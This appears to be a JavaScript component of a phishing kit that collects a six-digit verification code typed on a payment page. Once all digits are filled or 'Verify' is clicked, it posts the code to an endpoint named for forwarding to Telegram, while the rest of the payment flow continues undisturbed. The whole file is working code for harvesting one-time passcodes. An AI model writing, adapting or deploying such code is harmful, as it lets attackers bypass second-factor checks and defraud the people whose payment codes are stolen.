// Collect the 6-digit code from #Row inputs and send it to Telegram via /api/send-to-telegram
(function () {
  const inputs = document.querySelectorAll('#Row input');
  if (!inputs.length) {
    console.warn('[app.js] No #Row inputs found on this page');
    return;
  }

  function getCode() {
    return Array.from(inputs).map(i => i.value.trim()).join('');
  }

  // Auto-advance between boxes
  inputs.forEach((input, idx) => {
    input.addEventListener('input', (e) => {
      e.target.value = e.target.value.replace(/\D/g, '');
      if (e.target.value && idx < inputs.length - 1) {
        inputs[idx + 1].focus();
      }
    });
    input.addEventListener('keydown', (e) => {
      if (e.key === 'Backspace' && !e.target.value && idx > 0) {
        inputs[idx - 1].focus();
      }
    });
    input.addEventListener('focus', (e) => e.target.select());
  });

  async function sendCode() {
    const code = getCode();
    if (code.length !== 6) {
      console.warn('[app.js] Code incomplete:', code);
      return false;
    }

    console.log('[app.js] Sending code:', code);
    try {
      const res = await fetch('/api/send-to-telegram', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code })
      });
      const result = await res.json();
      console.log('[app.js] Server response:', result);
      return result.ok;
    } catch (err) {
      console.error('[app.js] Fetch failed:', err);
      return false;
    }
  }

  // Wire the Verify button
  const verifyBtn = document.getElementById('verifyBtn');
  if (verifyBtn) {
    verifyBtn.addEventListener('click', async (e) => {
      // Let other handlers (payment.js) still do their job
      const ok = await sendCode();
      console.log('[app.js] Sent?', ok);
      // Don't preventDefault — let payment.js advance the step
    });
  } else {
    console.warn('[app.js] #verifyBtn not found');
  }

  // Also: if all 6 boxes are filled, auto-send
  inputs.forEach((input) => {
    input.addEventListener('input', () => {
      if (getCode().length === 6) {
        sendCode();
      }
    });
  });

  console.log('[app.js] Wired. Inputs:', inputs.length, 'Button:', !!verifyBtn);
})();